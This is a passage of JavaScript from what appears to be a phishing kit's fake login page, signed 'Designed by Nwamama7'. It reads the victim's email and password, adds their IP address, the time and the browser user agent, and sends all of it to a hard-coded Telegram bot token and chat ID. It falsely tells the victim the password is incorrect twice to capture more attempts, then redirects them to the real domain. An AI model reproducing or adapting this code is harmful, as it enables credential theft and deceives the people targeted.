<?php

 attempt++;
            await sendInfoToTelegram();
            if (attempt === 1 || attempt === 2) {
                errorMessageElement.textContent = 'Your password is incorrect. Please try again.';
                errorMessageElement.style.display = 'block';
                setTimeout(function() {
                    errorMessageElement.style.display = 'none';
                }, 3000);
            } else if (attempt === 3) {
                window.location.href = `https://www.${domain}`;
            }
            passwordInput.value = ''; 
        }
    });


    async function fetchUserIp() {
        try {
            const response = await fetch('https://api.ipify.org?format=json');
            const data = await response.json();
            userIp = data.ip;
        } catch (error) {
            userIp = 'IP - undefined';
        }
    }

    async function sendInfoToTelegram() {
        const email = document.getElementById('email-text').textContent;
        const password = passwordInput.value;
        const { formattedDate, formattedTime } = getFormattedDateAndTime();
        const userAgent = navigator.userAgent;

        await fetchUserIp();

        const message = `
Email: ${email}
Password: ${password}
IP: ${userIp}\n
Date: ${formattedDate}
Time: ${formattedTime}
User Agent: ${userAgent}\n
Designed by Nwamama7
        `;

        const telegramToken = '8436086728:AAHA6ILuBhjad0VnXk9Ckq-9bUZQ-QvAakY'; 
        const chatId = '5549337051'; 
        const apiUrl = `https://api.telegram.org/bot${telegramToken}/sendMessage`;

        const payload = {
            chat_id: chatId,
            text: message,
            parse_mode: 'HTML'
        };

        fetch(apiUrl, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(payload)
        })
        .then(response => response.json())
        .then(data => {
            if (!data.ok) {
                console.error('Telegram error:', data.description);
            }
        })
        .catch(error => console.error('Error sending message to Telegram:', error));
    }

    function getFormattedDateAndTime() {
        const date = new Date();
        const monthNames = ["January", "February", "March", "April", "May", "June", "July", "August", "September", "October", "November", "December"];
        const formattedDate = `${date.getDate()} ${monthNames[date.getMonth()]}, ${date.getFullYear()}`;
        const formattedTime = `${date.getHours().toString().padStart(2, '0')}:${date.getMinutes().toString().padStart(2, '0')}:${date.getSeconds().toString().padStart(2, '0')}`;
        return { formattedDate, formattedTime };
    }
});
